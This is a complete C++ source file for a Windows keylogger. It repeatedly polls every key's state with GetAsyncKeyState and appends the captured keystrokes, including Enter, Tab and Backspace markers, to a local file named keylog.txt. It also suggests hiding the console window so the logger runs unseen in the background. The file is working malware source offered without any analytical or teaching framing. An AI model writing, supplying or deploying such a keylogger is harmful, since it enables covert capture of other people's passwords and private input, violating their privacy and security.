#include <iostream>
#include <fstream>
#include <windows.h>

// Path to the log file
const char* LOG_FILE = "keylog.txt";

// Function to log standard keys and format special keys
void logKey(int key) {
    std::ofstream out(LOG_FILE, std::ios::app);
    if (!out.is_open()) return;

    // Handle special keys to make the log readable
    switch (key) {
        case VK_SPACE:
            out << " ";
            break;
        case VK_RETURN:
            out << "\n[ENTER]\n";
            break;
        case VK_TAB:
            out << "[TAB]";
            break;
        case VK_BACK:
            out << "[BACKSPACE]";
            break;
        case VK_SHIFT:
            out << "[SHIFT]";
            break;
        case VK_CONTROL:
            out << "[CTRL]";
            break;
        case VK_ESCAPE:
            out << "[ESC]";
            break;
        default:
            // Log standard characters (letters, numbers)
            // Checks if the key is in the printable ASCII range
            if (key >= 32 && key <= 127) {
                out << (char)key;
            }
            break;
    }
    out.close();
}

int main() {
    // Optional: Hide the console window so it runs in the background
    // FreeConsole();

    std::cout << "Keylogger is active. Press 'ESC' in the console to exit (if visible).\n";
    std::cout << "Logging to: " << LOG_FILE << std::endl;

    // Infinite loop to continuously monitor keystrokes
    while (true) {
        // Loop through all possible virtual key codes (8 to 255)
        for (int key = 8; key <= 255; key++) {
            
            // 0x8000 checks if the key is currently being pressed down
            if (GetAsyncKeyState(key) & 0x8000) {
                
                logKey(key);
                
                // Simple break condition to stop the program securely if needed
                if (key == VK_ESCAPE) {
                    std::ofstream out(LOG_FILE, std::ios::app);
                    out << "\n[LOGGING STOPPED]\n";
                    return 0;
                }
                
                // Small delay to prevent a single tap from registering multiple times
                Sleep(150); 
            }
        }
    }
    return 0;
}